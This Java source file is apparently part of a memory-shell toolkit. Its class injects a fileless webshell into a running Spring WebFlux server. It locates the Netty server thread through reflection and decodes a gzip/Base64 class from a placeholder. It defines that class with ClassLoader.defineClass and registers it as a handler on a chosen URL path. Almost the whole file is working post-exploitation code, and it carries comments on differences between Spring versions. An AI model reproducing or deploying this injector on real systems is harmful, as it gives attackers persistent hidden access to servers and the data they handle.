package com.reajason.javaweb.memshell.injector.springwebflux;

import org.springframework.web.method.HandlerMethod;
import org.springframework.web.reactive.result.method.RequestMappingInfo;
import org.springframework.web.reactive.result.method.annotation.RequestMappingHandlerMapping;
import org.springframework.web.server.ServerWebExchange;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.Collection;
import java.util.List;
import java.util.Set;
import java.util.zip.GZIPInputStream;

/**
 * @author ReaJason
 * @since 2024/12/25
 */
public class SpringWebFluxHandlerMethodInjector {

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public SpringWebFluxHandlerMethodInjector() {
        try {
            Object webHandler = getWebHandler();
            Object handlerMethod = getShell();
            inject(webHandler, handlerMethod);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public Object getWebHandler() throws Exception {
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread thread : threads) {
            if (thread.getClass().getName().contains("NettyWebServer")) {
                Object nettyWebServer = getFieldValue(thread, "this$0");
                // Spring Boot 2.3+ 的字段名是 handler，2.0 ~ 2.2 是 handlerAdapter
                Object reactorHttpHandlerAdapter = getFieldValue(nettyWebServer, "handler", "handlerAdapter");
                Object httpHandler = getFieldValue(reactorHttpHandlerAdapter, "httpHandler");
                // Boot 2.0 ~ 2.2 的 HttpHandler 是 ServerManager（字段 handler），
                // 2.3+ 是 DelayedInitializationHttpHandler（字段 delegate），
                // 再往下才是 HttpWebHandlerAdapter / ExceptionHandlingWebHandler / FilteringWebHandler
                return findWebHandler(httpHandler, "FilteringWebHandler");
            }
        }
        return null;
    }

    private Object findWebHandler(Object handler, String className) throws Exception {
        while (handler != null) {
            if (handler.getClass().getName().contains(className)) {
                return handler;
            }
            try {
                handler = getFieldValue(handler, "delegate", "handler");
            } catch (NoSuchFieldException e) {
                return null;
            }
        }
        return null;
    }

    private Object getShell() throws Exception {
        ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
        Object interceptor = null;
        try {
            interceptor = classLoader.loadClass(getClassName()).newInstance();
        } catch (Exception e) {
            byte[] clazzByte = gzipDecompress(java.util.Base64.getDecoder().decode(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
            defineClass.setAccessible(true);
            Class<?> clazz = (Class<?>) defineClass.invoke(classLoader, clazzByte, 0, clazzByte.length);
            interceptor = clazz.newInstance();
        }
        return interceptor;
    }

    @SuppressWarnings("unchecked")
    public void inject(Object webHandler, Object handlerMethod) throws Exception {
        Object handler = getFieldValue(webHandler, "delegate");
        List<Object> handlerMappings = (List<Object>) invokeMethod(handler, "getHandlerMappings", null, null);
        RequestMappingHandlerMapping requestMappingHandlerMapping = null;
        for (Object handlerMapping : handlerMappings) {
            if (handlerMapping.getClass().getName().contains("RequestMappingHandlerMapping")) {
                requestMappingHandlerMapping = (RequestMappingHandlerMapping) handlerMapping;
                break;
            }
        }
        Collection<HandlerMethod> values = requestMappingHandlerMapping.getHandlerMethods().values();
        Method method = handlerMethod.getClass().getMethod("invoke", ServerWebExchange.class);
        for (HandlerMethod value : values) {
            if (value.getMethod().equals(method)) {
                System.out.println("handlerMethod already injected");
                return;
            }
        }
        RequestMappingInfo requestMappingInfo = RequestMappingInfo.paths(getUrlPattern()).build();
        // Spring 5.0 / 5.1 只有 AbstractHandlerMethodMapping 的泛型方法（擦除后是 Object），
        // 5.2+ 的 RequestMappingHandlerMapping 同时有具体重载和桥方法，统一按 Object 查找
        invokeMethod(requestMappingHandlerMapping, "registerHandlerMethod", new Class[]{Object.class, Method.class, Object.class}, new Object[]{handlerMethod, method, requestMappingInfo});
        System.out.println("handlerMethod inject successful");
    }

    @SuppressWarnings("all")
    public static Object invokeMethod(Object obj, String methodName, Class<?>[] paramClazz, Object[] param) throws
            Exception {
        Class<?> clazz = (obj instanceof Class) ? (Class<?>) obj : obj.getClass();
        Method method = null;
        while (clazz != null && method == null) {
            try {
                if (paramClazz == null) {
                    method = clazz.getDeclaredMethod(methodName);
                } else {
                    method = clazz.getDeclaredMethod(methodName, paramClazz);
                }
            } catch (NoSuchMethodException e) {
                clazz = clazz.getSuperclass();
            }
        }
        if (method == null) {
            throw new NoSuchMethodException("Method not found: " + methodName);
        }
        method.setAccessible(true);
        return method.invoke(obj instanceof Class ? null : obj, param);
    }

    @SuppressWarnings("all")
    public static byte[] gzipDecompress(byte[] compressedData) throws IOException {
        try (ByteArrayOutputStream out = new ByteArrayOutputStream();
             GZIPInputStream gzipInputStream = new GZIPInputStream(new ByteArrayInputStream(compressedData))) {
            byte[] buffer = new byte[4096];
            int n;
            while ((n = gzipInputStream.read(buffer)) > 0) {
                out.write(buffer, 0, n);
            }
            return out.toByteArray();
        }
    }

    @SuppressWarnings("all")
    public static Object getFieldValue(Object obj, String... names) throws Exception {
        Class<?> clazz = obj.getClass();
        while (clazz != Object.class) {
            for (String name : names) {
                try {
                    Field field = clazz.getDeclaredField(name);
                    field.setAccessible(true);
                    return field.get(obj);
                } catch (NoSuchFieldException ignored) {
                }
            }
            clazz = clazz.getSuperclass();
        }
        throw new NoSuchFieldException(obj.getClass().getName() + " Field not found: " + java.util.Arrays.toString(names));
    }
}
